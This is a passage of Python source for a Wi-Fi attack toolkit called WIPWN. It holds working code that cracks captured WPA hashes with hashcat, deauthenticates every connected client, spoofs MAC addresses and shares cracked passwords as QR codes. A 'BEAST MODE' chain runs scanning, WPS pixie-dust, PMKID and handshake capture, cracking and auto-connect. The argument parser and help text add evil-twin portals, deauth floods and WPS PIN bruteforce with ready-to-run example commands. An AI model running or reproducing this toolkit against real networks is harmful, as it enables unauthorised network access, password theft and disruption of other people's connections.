    cmd = ["hashcat", "-m", "22000"]
    if getattr(args, "mask", None):
        cmd += ["-a", "3", args.mask]
    else:
        wl = Path(args.wordlist) if getattr(args, "wordlist", None) else load_wordlist_default()
        cmd += ["-a", "0", str(wl)]
        if getattr(args, "rules", False):
            rp = None
            if isinstance(args.rules, str) and Path(args.rules).exists():
                rp = args.rules
            else:
                rp = _hashcat_rule()
            if rp:
                cmd += ["-r", rp]
            else:
                warn("no hashcat rule file found — running without --rules")
    cmd.append(str(hc))
    step("$ " + " ".join(cmd))
    p = run(cmd, timeout=None)
    if p.returncode not in (0, 1):
        warn("hashcat exited with rc=%s" % p.returncode)
    out = run_out(["hashcat", "-m", "22000", "--show", str(hc)], timeout=120)
    found = 0
    for ln in (out or "").splitlines():
        if ":" not in ln:
            continue
        hpart, psk = ln.rsplit(":", 1)
        rec = parse_22000(hpart)
        if not rec:
            continue
        ssid = rec_essid_bytes(rec).decode("utf-8", "replace")
        if ssid and psk and loot.add_cracked(ssid, psk, "", "hashcat"):
            found += 1
            ok("%s -> %s" % (ssid, psk))
    if found:
        loot.save()
    else:
        info("no new cracked hashes")
    return 0


# ---------------------------------------------------------------------
#  connected clients (iw station dump) + MAC spoof
# ---------------------------------------------------------------------

def parse_iw_stations(out: str) -> List[Dict[str, str]]:
    rows: List[Dict[str, str]] = []
    cur: Optional[Dict[str, str]] = None
    for ln in (out or "").splitlines():
        s = ln.strip()
        if s.startswith("Station "):
            if cur:
                rows.append(cur)
            mac = s.split()[1].split("(")[0].strip()
            cur = {"mac": mac, "signal": "", "rx": "", "tx": "", "inactive": ""}
        elif cur is not None:
            if s.startswith("signal:"):
                cur["signal"] = s.split(":", 1)[1].strip().split()[0]
            elif s.startswith("rx bytes:"):
                cur["rx"] = s.split(":", 1)[1].strip()
            elif s.startswith("tx bytes:"):
                cur["tx"] = s.split(":", 1)[1].strip()
            elif s.startswith("inactive time:"):
                cur["inactive"] = s.split(":", 1)[1].strip()
    if cur:
        rows.append(cur)
    return rows


def cmd_clients(args: Any) -> int:
    require_root()
    iface = getattr(args, "iface", None) or _iface_or_default(None)
    rc, out = run_rc(["iw", "dev", iface, "station", "dump"], timeout=10, root=True)
    rows = parse_iw_stations(out)
    if not rows:
        warn("no associated clients seen on %s" % iface)
        return 0
    table(["#", "CLIENT MAC", "SIGNAL", "RX", "TX", "INACTIVE"],
          [[i, r["mac"], r["signal"], r["rx"], r["tx"], r["inactive"]]
           for i, r in enumerate(rows, 1)], "clients on %s" % iface)
    if getattr(args, "kick", False):
        bssid = getattr(args, "bssid", None)
        if not bssid:
            bad("--kick needs --bssid <ap>")
            return 1
        for r in rows:
            deauth_attack(iface, bssid, client=r["mac"], count=4, use_aireplay=False)
        ok("kicked %d client(s)" % len(rows))
    return 0


def random_mac() -> str:
    b = [random.randint(0, 255) for _ in range(6)]
    b[0] = (b[0] | 0x02) & 0xFE
    return ":".join("%02x" % x for x in b)


def cmd_mac(args: Any) -> int:
    require_root()
    iface = getattr(args, "iface", None) or _iface_or_default(None)
    if getattr(args, "random", False) and has("macchanger"):
        p = run(["macchanger", "-r", iface], timeout=20, root=True)
        if p.returncode == 0:
            ok("MAC randomized on %s" % iface)
            return 0
    new = getattr(args, "set", None) or random_mac()
    run(["ip", "link", "set", iface, "down"], timeout=10, root=True)
    p = run(["ip", "link", "set", "dev", iface, "address", new], timeout=10, root=True)
    run(["ip", "link", "set", iface, "up"], timeout=10, root=True)
    if p.returncode == 0:
        ok("MAC spoofed on %s -> %s" % (iface, new))
        return 0
    bad("could not change MAC (driver / root restriction)")
    return 1


# ---------------------------------------------------------------------
#  Wi-Fi QR share
# ---------------------------------------------------------------------

def wifi_qr_string(ssid: str, psk: Optional[str] = None,
                   hidden: bool = False, enc: str = "WPA") -> str:
    def esc(x: str) -> str:
        return re.sub(r'([\\;,":])', r"\\\1", x or "")
    return "WIFI:T:%s;S:%s;P:%s;H:%s;;" % (
        enc, esc(ssid), esc(psk or ""), "true" if hidden else "false")


def cmd_qr(args: Any) -> int:
    loot = Loot()
    ssid, psk = getattr(args, "ssid", None), getattr(args, "psk", None)
    if not ssid and getattr(args, "last", False):
        cr = loot.cracked()
        if cr:
            ssid, psk = cr[-1].get("ssid"), cr[-1].get("psk")
    if not ssid:
        bad("usage:  wipwn.py qr --ssid <name> [--psk <pass>]   |   wipwn.py qr --last")
        return 1
    if psk is None:
        psk = loot.cracked_psk(ssid) or ""
    payload = wifi_qr_string(ssid, psk if psk else None)
    print()
    if has("qrencode"):
        p = run(["qrencode", "-t", "ANSIUTF8", "-o", "-", payload], timeout=10)
        if p.returncode == 0 and p.stdout:
            print(p.stdout)
            return 0
    print("  " + payload)
    hint("install qrencode for a scannable QR:  wipwn.py install --full")
    return 0


# ---------------------------------------------------------------------
#  BEAST MODE: full auto chain
# ---------------------------------------------------------------------

def cmd_pwn(args: Any) -> int:
    require_root()
    loot = Loot()
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    target: Optional[Dict[str, Any]] = None
    bssid = ""
    ssid = ""
    ch: Optional[int] = None
    psk: Optional[str] = None
    try:
        step("phase 1/5 · scanning")
        nets = scan_networks(mon, seconds=getattr(args, "seconds", 30) or 30)
        merge_scan(loot, nets)
        if not nets:
            bad("no networks found")
            return 1
        print_networks(nets)
        if getattr(args, "target", None):
            t = args.target.lower()
            for n in nets:
                if (n.get("bssid") or "").lower() == t or (n.get("ssid") or "").lower() == t:
                    target = n
                    break
            if not target:
                bad("target not found in scan results")
                return 1
        else:
            target = pick_network(loot)
            if not target:
                return 0
        bssid = (target.get("bssid") or "").lower()
        ch = target.get("channel")
        ssid = target.get("ssid") or ""
        if ch:
            set_channel(mon, ch)
        info("target: %s  %s  ch=%s  enc=%s  wps=%s" % (
            ssid, bssid, ch, target.get("enc"), target.get("wps")))
        if ssid:
            psk = loot.cracked_psk(ssid)

        if not psk and target.get("wps") and (has("reaver") or has("pixiewps")):
            step("phase 2/5 · WPS pixie-dust")
            out = wps_attack(mon, bssid, ch, mode="pixie", timeout=180, ssid=ssid)
            if out.get("psk"):
                psk = out["psk"]
                loot.add_cracked(ssid, psk, bssid, "wps-pixie")
                ok("WPS -> PSK %s" % psk)

        if not psk:
            step("phase 3/5 · PMKID capture")
            _path, recs = pmkid_capture(mon, bssid, ch,
                                        seconds=getattr(args, "pmkid_seconds", 30) or 30,
                                        ssid=ssid)
            for r in recs:
                r["ssid_str"] = ssid or r.get("ssid_str", "")
                loot.add_hash(r)
            if recs:
                ok("PMKID: %d record(s)" % len(recs))

        if not psk and not loot.hashes():
            step("phase 4/5 · handshake capture")
            _cap, recs = capture_handshake(mon, bssid, ch, ssid,
                                           seconds=getattr(args, "hs_seconds", 60) or 60)
            for r in recs:
                r["ssid_str"] = ssid
                loot.add_hash(r)
            if recs:
                ok("handshake: %d record(s)" % len(recs))
        loot.save()
    finally:
        mon_disable(mon, base)

    if not psk:
        step("phase 5/5 · cracking")
        hashes = loot.hashes()
        if not hashes:
            bad("nothing captured to crack")
            hint("move closer, make sure a client is connected, then try again")
            return 1
        wl = Path(args.wordlist) if getattr(args, "wordlist", None) else None
        if wl is None:
            ensure_dirs()
            wl = WL_DIR / ("smart-%s.txt" % ts_file())
            n = 0
            with open(wl, "w", encoding="utf-8") as f:
                for w in iter_smart_words(ssid, bssid):
                    f.write(w + "\n")
                    n += 1
            info("smart wordlist: %d candidate(s)" % n)
            default_wl = load_wordlist_default()
            words: Iterable[str] = itertools.chain(iter_wordlist(wl), iter_wordlist(default_wl))
        else:
            words = iter_wordlist(wl)
        sess = CrackSession(hashes)
        sess.run(words, label="pwn")
        hits = apply_hits(sess, loot, source="pwn")
        if hits:
            psk = hits[0]["psk"]
            ssid = hits[0].get("ssid") or ssid
            ok("cracked: %s -> %s" % (ssid, psk))
        else:
            bad("wordlist did not match")
            hint("try a bigger list:  wipwn.py crack --rules --wordlist <big.txt>")
            return 1

    if psk:
        ok("password: %s" % psk)
        if not getattr(args, "no_connect", False):
            return 0 if connect_wifi(ssid, psk, loot=loot) else 1
    return 0


# ---------------------------------------------------------------------
#  extra interactive menu dispatch
# ---------------------------------------------------------------------

def menu_ext_dispatch(key: str, loot: Loot) -> bool:
    """Handle the WIPWN 4.0.0 menu entries (11..19). Returns True if handled."""
    if key not in ("11", "12", "13", "14", "15", "16", "17", "18", "19"):
        return False
    try:
        if key == "11":
            bssid = _ask("target BSSID (empty = pick from loot)", "")
            ns = argparse.Namespace(
                bssid=bssid or None, channel=None, iface=None,
                client=_ask("client MAC (empty = broadcast)", "") or None,
                count=8, continuous=_confirm("continuous flood?"), rounds=0,
                delay=0.5, no_restore=False)
            cmd_deauth(ns)
        elif key == "12":
            ns = argparse.Namespace(iface=None,
                                    seconds=int(_ask("seconds", "30") or 30),
                                    channel=None, no_hop=False, no_restore=False)
            cmd_hidden(ns)
        elif key == "13":
            ns = argparse.Namespace(ssid=None, bssid="",
                                    all=_confirm("all networks in loot?"),
                                    out=None, crack=_confirm("crack hashes with it now?"))
            cmd_wordlist(ns)
        elif key == "14":
            p = write_html_report(loot)
            ok("html report -> %s" % p)
        elif key == "15":
            ns = argparse.Namespace(hashfile=None, wordlist=None, mask=None, rules=False)
            cmd_hashcat(ns)
        elif key == "16":
            ns = argparse.Namespace(full=_confirm("install the full toolkit?"),
                                    wps=False, no_update=False, dry_run=False)
            cmd_install(ns)
        elif key == "17":
            cmd_qr(argparse.Namespace(ssid=None, psk=None, last=True))
        elif key == "18":
            ns = argparse.Namespace(target=None, iface=None, seconds=30, hs_seconds=60,
                                    pmkid_seconds=30, wordlist=None, no_connect=False)
            cmd_pwn(ns)
        elif key == "19":
            ns = argparse.Namespace(iface=None, kick=_confirm("deauth every client?"),
                                    bssid=None)
            cmd_clients(ns)
    except Exception as e:
        bad("error: %s" % e)
    return True


# =====================================================================
#  CLI
# =====================================================================

SUBCOMMANDS = {
    "menu", "check", "selftest", "mon", "scan", "handshake", "pmkid", "sae",
    "ose", "wps", "crack", "connect", "eviltwin", "loot", "auto", "deauth",
    "hidden", "wordlist", "report", "hashcat", "clients", "mac", "vendor",
    "install", "doctor", "qr", "pwn", "selftest",
}


def _hrow(flag: str, desc: str, w: int = 26) -> None:
    print("    " + paint(flag.ljust(w), A.BGREEN, A.BOLD) + paint(desc, A.GRAY))


def _hsec(title: str) -> None:
    line = "─" * max(4, min(58 - len(title), 40))
    print()
    print(paint("  ── " + title + " " + line, A.BYELLOW, A.BOLD))


def print_colored_help() -> None:
    """Hand-drawn colored help screen (no argparse dump)."""
    banner()
    print(paint("  One-line WPS attack commands - no subcommand needed.", A.BCYAN, A.BOLD))

    _hsec("USAGE")
    print("    " + paint("sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K",
                          A.BWHITE, A.BOLD))
    print("    " + paint("sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B "
                          "--bruteforce-threads 8 --pin-limit 5000", A.BWHITE, A.BOLD))
    print("    " + paint("sudo python3 wipwn.py -i wlan0 --scan", A.BWHITE, A.BOLD))

    _hsec("TARGET")
    _hrow("-i, --interface IFACE", "wireless interface (default: wlan0)")
    _hrow("-b, --bssid AA:BB:..", "target AP MAC address")
    _hrow("-p, --pin PIN", "try one specific WPS PIN")
    _hrow("-N, --null-pin", "try the null PIN (00000000)")
    _hrow("--pbc", "push-button connect")

    _hsec("ATTACK")
    _hrow("-K, --pixie-dust", "Pixie Dust attack (offline PIN recovery)")
    _hrow("-B, --online-bruteforce", "online WPS PIN bruteforce (resumable)")
    _hrow("--pin-limit N", "stop after N PIN attempts (0 = unlimited)")
    _hrow("--bruteforce-threads N", "worker threads for PIN candidates (default 4)")
    _hrow("--scan-only, --scan", "list WPS networks only (iw scan)")

    _hsec("OPTIONS")
    _hrow("-k, --kill", "kill processes that fight the interface")
    _hrow("-r, --restore", "restore killed processes on exit")
    _hrow("-w, --write", "write recovered credentials to file")
    _hrow("-l, --loop", "run in a loop")
    _hrow("-c, --clear", "clear screen on every scan")
    _hrow("-d, --delay SEC", "delay between PIN attempts")
    _hrow("-t, --timeout SEC", "wait after a WPS lock (default 60)")
    _hrow("-F, --pixie-force", "pixiewps --force (full range)")
    _hrow("-S, --show-pixie", "print the pixiewps command")
    _hrow("-I, --iface-down", "bring the interface down when done")
    _hrow("-M, --mtk-wifi", "MediaTek Wi-Fi driver toggle")
    _hrow("-D, --dont-touch-settings", "leave Android Wi-Fi settings alone")
    _hrow("--reverse-scan", "list networks in reverse order")
    _hrow("--vuln-list FILE", "custom vulnerable-device list")
    _hrow("-v, --verbose", "verbose output")
    _hrow("--no-color", "disable ANSI colors")
    _hrow("--debug", "show tracebacks")
    _hrow("-h, --help", "this help screen")
    _hrow("--version", "print version")

    _hsec("EXAMPLES")
    ex = [
        ("1. Basic target attack",
         "sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K"),
        ("2. Multi-threaded bruteforce",
         "sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF --online-bruteforce "
         "--bruteforce-threads 8 --pin-limit 5000"),
        ("3. Scan WPS networks",
         "sudo python3 wipwn.py -i wlan0 --scan"),
        ("4. Loop + kill/write",
         "sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -k -r -w -l"),
        ("5. Null PIN",
         "sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -N"),
        ("6. Full auto beast mode",
         "sudo python3 wipwn.py pwn --target AA:BB:CC:DD:EE:FF"),
    ]
    for title, cmd in ex:
        print("    " + paint(title, A.BMAGENTA, A.BOLD))
        print("      " + paint("$ " + cmd, A.BWHITE))

    _hsec("MORE COMMANDS")
    print("    " + paint("scan  handshake  pmkid  sae  deauth  hidden  crack  wordlist",
                          A.BCYAN))
    print("    " + paint("hashcat  vendor  clients  mac  loot  eviltwin  connect  report",
                          A.BCYAN))
    print("    " + paint("qr  auto  pwn  install  check  doctor  selftest  menu  mon  wps",
                          A.BCYAN))
    print("    " + paint("run  ", A.GRAY)
          + paint("python3 wipwn.py <command> --help", A.BWHITE)
          + paint("  for the full option list", A.GRAY))
    print()


def build_parser() -> argparse.ArgumentParser:
    """Build the argparse tree (flat OneShot flags are handled in main())."""
    p = argparse.ArgumentParser(
        prog="wipwn.py",
        description="WIPWN %s - wireless pwn toolkit for Termux/Android, Linux, macOS" "  ·  by Mohammad Alamin (@anbuinfosec)" % VERSION,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
examples:
  wipwn.py                              interactive menu (colored)
  wipwn.py check
  wipwn.py scan -i wlan0 -s 30
  wipwn.py handshake aa:bb:cc:dd:ee:ff -c 6 -s 60
  wipwn.py pmkid aa:bb:cc:dd:ee:ff
  wipwn.py wps scan
  wipwn.py wps pixie aa:bb:cc:dd:ee:ff -c 6
  wipwn.py wps pins aa:bb:cc:dd:ee:ff
  wipwn.py ose -i wlan0 -P                 # pixie dust (no monitor mode)
  wipwn.py ose -i wlan0 -B                 # online PIN bruteforce (resumable)
  wipwn.py ose -i wlan0 --scan-only        # iw WPS scanner
  wipwn.py crack --rules --wordlist rockyou.txt
  wipwn.py crack --mask "?u?l?l?l?l?d?d?d"
  wipwn.py connect --last
  wipwn.py eviltwin "MyWiFi" -c 6
  wipwn.py pwn --target aa:bb:cc:dd:ee:ff        # BEAST MODE full auto
  wipwn.py deauth aa:bb:cc:dd:ee:ff -c 6
  wipwn.py hidden -i wlan0 -s 40
  wipwn.py wordlist --ssid "MyWiFi"
  wipwn.py hashcat -w rockyou.txt --rules
  wipwn.py report
  wipwn.py vendor --scan
  wipwn.py install --full
""")
    p.add_argument("--version", action="version", version="wipwn BEAST %s" % VERSION)
    p.add_argument("--no-color", action="store_true", help="disable ANSI colors")
    p.add_argument("--debug", action="store_true", help="verbose internal errors")
    sub = p.add_subparsers(dest="cmd")

    def add(name: str, func: Any, help: str) -> argparse.ArgumentParser:
        sp = sub.add_parser(name, help=help)
        sp.set_defaults(func=func)
        return sp

    add("menu", cmd_menu, "interactive colored menu")
    add("check", cmd_check, "environment / tools / interfaces")
    add("selftest", cmd_selftest, "run internal crypto + parser self test")

    sp = add("mon", cmd_mon, "monitor mode on/off/status")
    sp.add_argument("action", nargs="?", default="up", choices=["up", "down", "status"])
    sp.add_argument("-i", "--iface")

    sp = add("scan", cmd_scan, "scan networks")
    sp.add_argument("-i", "--iface")
    sp.add_argument("-s", "--seconds", type=int, default=25)
    sp.add_argument("--band", default="abg")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--filter")
    sp.add_argument("--no-restore", action="store_true")

    sp = add("handshake", cmd_handshake, "capture a WPA2 handshake")
    sp.add_argument("bssid")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--ssid", default="")
    sp.add_argument("-s", "--seconds", type=int, default=60)
    sp.add_argument("--client")
    sp.add_argument("--no-deauth", action="store_true")
    sp.add_argument("-i", "--iface")

    sp = add("pmkid", cmd_pmkid, "capture a PMKID")
    sp.add_argument("bssid")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--ssid", default="")
    sp.add_argument("-s", "--seconds", type=int, default=45)
    sp.add_argument("-i", "--iface")

    sp = add("sae", cmd_sae, "WPA3/SAE capture + notes")
    sp.add_argument("bssid")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--ssid", default="")
    sp.add_argument("-s", "--seconds", type=int, default=30)
    sp.add_argument("-i", "--iface")

    sp = add("ose", cmd_ose, "WPS suite - OneShot mode, no monitor mode")
    sp.add_argument("-i", "--iface", "--interface", dest="iface", default="wlan0")
    sp.add_argument("-b", "--bssid")
    sp.add_argument("-p", "--pin")
    sp.add_argument("-N", "--null-pin", action="store_true", dest="null_pin")
    sp.add_argument("-P", "-K", "--pixie", "--pixie-dust", action="store_true",
                    dest="pixie_dust")
    sp.add_argument("-B", "-ob", "--bruteforce", "--online-bruteforce",
                    action="store_true")
    sp.add_argument("--pin-limit", type=int, default=0, metavar="N",
                    help="stop after N PIN attempts (0 = unlimited)")
    sp.add_argument("--bruteforce-threads", type=int, default=4, metavar="N",
                    dest="bruteforce_threads",
                    help="worker threads for PIN candidate generation (default 4)")
    sp.add_argument("--pbc", "--push-button-connect", action="store_true", dest="pbc")
    sp.add_argument("-k", "--kill", action="store_true")
    sp.add_argument("-r", "--restore", action="store_true")
    sp.add_argument("-w", "--write", action="store_true")
    sp.add_argument("-l", "--loop", action="store_true")
    sp.add_argument("-c", "--clear", action="store_true")
    sp.add_argument("-d", "--delay", type=float, default=0)
    sp.add_argument("-t", "--timeout", type=float, default=60)
    sp.add_argument("-F", "--pixie-force", action="store_true", dest="pixie_force")
    sp.add_argument("-S", "--show-pixie", action="store_true", dest="show_pixie")
    sp.add_argument("-I", "--iface-down", action="store_true", dest="iface_down")
    sp.add_argument("-M", "--mtk-wifi", action="store_true", dest="mtk_wifi")
    sp.add_argument("-D", "--dont-touch-settings", action="store_true",
                    dest="dont_touch_settings")
    sp.add_argument("--reverse-scan", action="store_true", dest="reverse_scan")
    sp.add_argument("--vuln-list")
    sp.add_argument("--scan-only", "--scan", action="store_true", dest="scan_only")
    sp.add_argument("-v", "--verbose", action="store_true")

    sp = add("wps", cmd_wps, "WPS scan / pixie / pin / brute / pins")
    sp.add_argument("action", choices=["scan", "pixie", "pin", "brute", "pins"])
    sp.add_argument("bssid", nargs="?")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--ssid", default="")
    sp.add_argument("-s", "--seconds", type=int, default=30)
    sp.add_argument("-p", "--pin")
    sp.add_argument("--timeout", type=int, default=600)
    sp.add_argument("--bully", action="store_true")
    sp.add_argument("-i", "--iface")

    sp = add("crack", cmd_crack, "offline cracker (dict / rules / mask / numeric)")
    sp.add_argument("hashfile", nargs="?")
    sp.add_argument("-w", "--wordlist")
    sp.add_argument("--rules", action="store_true")
    sp.add_argument("--mask")
    sp.add_argument("--numeric", action="store_true")
    sp.add_argument("--min-len", type=int, default=4)
    sp.add_argument("--max-len", type=int, default=6)
    sp.add_argument("--workers", type=int)
    sp.add_argument("--max-seconds", type=float)
    sp.add_argument("--external", action="store_true", help="try hashcat first if installed")

    sp = add("connect", cmd_connect, "connect using a recovered PSK")
    sp.add_argument("--ssid")
    sp.add_argument("--psk")
    sp.add_argument("--last", action="store_true")
    sp.add_argument("-i", "--iface", default="wlan0")

    sp = add("eviltwin", cmd_eviltwin, "build an evil twin / captive portal kit")
    sp.add_argument("ssid")
    sp.add_argument("-c", "--channel", type=int, default=6)
    sp.add_argument("-i", "--iface", default="wlan0")

    sp = add("loot", cmd_loot, "inspect loot / report / export / clear")
    sp.add_argument("action", nargs="?", default="show",
                    choices=["show", "report", "export", "clear"])
    sp.add_argument("-o", "--out")

    sp = add("auto", cmd_auto, "scan -> pick -> capture -> crack -> connect")
    sp.add_argument("--target", help="bssid or ssid")
    sp.add_argument("-i", "--iface")
    sp.add_argument("-s", "--seconds", type=int, default=30)
    sp.add_argument("--hs-seconds", type=int, default=60)
    sp.add_argument("-w", "--wordlist")
    sp.add_argument("--no-connect", action="store_true")

    sp = add("deauth", cmd_deauth, "deauth flood an AP (kick clients)")
    sp.add_argument("bssid", nargs="?")
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("-i", "--iface")
    sp.add_argument("--client")
    sp.add_argument("-n", "--count", type=int, default=8)
    sp.add_argument("--continuous", action="store_true")
    sp.add_argument("--rounds", type=int, default=0)
    sp.add_argument("--delay", type=float, default=0.5)
    sp.add_argument("--no-restore", action="store_true")

    sp = add("hidden", cmd_hidden, "reveal hidden SSIDs (probe sniff)")
    sp.add_argument("-i", "--iface")
    sp.add_argument("-s", "--seconds", type=int, default=30)
    sp.add_argument("-c", "--channel", type=int)
    sp.add_argument("--no-hop", action="store_true")
    sp.add_argument("--no-restore", action="store_true")

    sp = add("wordlist", cmd_wordlist, "generate smart wifi wordlist from SSID/BSSID")
    sp.add_argument("--ssid")
    sp.add_argument("--bssid", default="")
    sp.add_argument("--all", action="store_true")
    sp.add_argument("-o", "--out")
    sp.add_argument("--crack", action="store_true")

    sp = add("report", cmd_report, "write an HTML report of the loot DB")
    sp.add_argument("-o", "--out")

    sp = add("hashcat", cmd_hashcat, "export 22000 and run hashcat")
    sp.add_argument("hashfile", nargs="?")
    sp.add_argument("-w", "--wordlist")
    sp.add_argument("--mask")
    sp.add_argument("--rules", nargs="?", const=True, default=False)

    sp = add("clients", cmd_clients, "list clients associated on an interface")
    sp.add_argument("-i", "--iface")
    sp.add_argument("--kick", action="store_true")
    sp.add_argument("-b", "--bssid")

    sp = add("mac", cmd_mac, "spoof interface MAC (random or --set)")
    sp.add_argument("-i", "--iface")
    sp.add_argument("--random", action="store_true")
    sp.add_argument("--set")

    sp = add("vendor", cmd_vendor, "OUI vendor lookup")
    sp.add_argument("mac", nargs="?")
    sp.add_argument("--scan", action="store_true")
    sp.add_argument("--offline", action="store_true")

    sp = add("install", cmd_install, "install dependencies (termux pkg / apt / dnf / pacman / brew)")
    sp.add_argument("--core", action="store_true")
    sp.add_argument("--wps", action="store_true")
    sp.add_argument("--full", action="store_true")
    sp.add_argument("--no-update", action="store_true")
    sp.add_argument("--dry-run", action="store_true")

    add("doctor", cmd_doctor, "deep environment diagnostics")

    sp = add("qr", cmd_qr, "wifi QR code for a cracked network")
    sp.add_argument("--ssid")
    sp.add_argument("--psk")
    sp.add_argument("--last", action="store_true")

    sp = add("pwn", cmd_pwn, "BEAST MODE: full auto scan->pixie->pmkid->hs->crack->connect")
    sp.add_argument("--target")
    sp.add_argument("-i", "--iface")
    sp.add_argument("-s", "--seconds", type=int, default=30)
    sp.add_argument("--hs-seconds", type=int, default=60)
    sp.add_argument("--pmkid-seconds", type=int, default=30)
    sp.add_argument("-w", "--wordlist")
    sp.add_argument("--no-connect", action="store_true")

    return p


def main(argv: Optional[Sequence[str]] = None) -> int:
    raw = list(sys.argv[1:] if argv is None else argv)
    init_colors()

    # global switches, honoured wherever they appear
    no_color = "--no-color" in raw
    debug = "--debug" in raw
    argv = [a for a in raw if a not in ("--no-color", "--debug")]
    if no_color:
        init_colors(False)

    # top-level help -> colored panel (never the raw argparse dump)
    if argv and argv[0] in ("-h", "--help", "help"):
        print_colored_help()
        return 0

    # OneShot-style flat usage:  wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K
    if argv and argv[0] not in SUBCOMMANDS and not argv[0].startswith("--version"):
        argv = ["ose"] + argv

    parser = build_parser()
    args = parser.parse_args(argv)
    if no_color:
        init_colors(False)
    if debug:
        os.environ["WIPWN_DEBUG"] = "1"
    ensure_dirs()
    fn = getattr(args, "func", None)
    if fn is None:
        fn = cmd_menu
    elif fn is cmd_menu:
        pass
    try:
        rc = fn(args)
        return int(rc or 0)
    except KeyboardInterrupt:
        print()
        warn("interrupted")
        return 130
    except ShError as e:
        bad(str(e))
        return 1
    except Exception as e:
        bad("error: %s" % e)
        if os.environ.get("WIPWN_DEBUG"):
            traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())
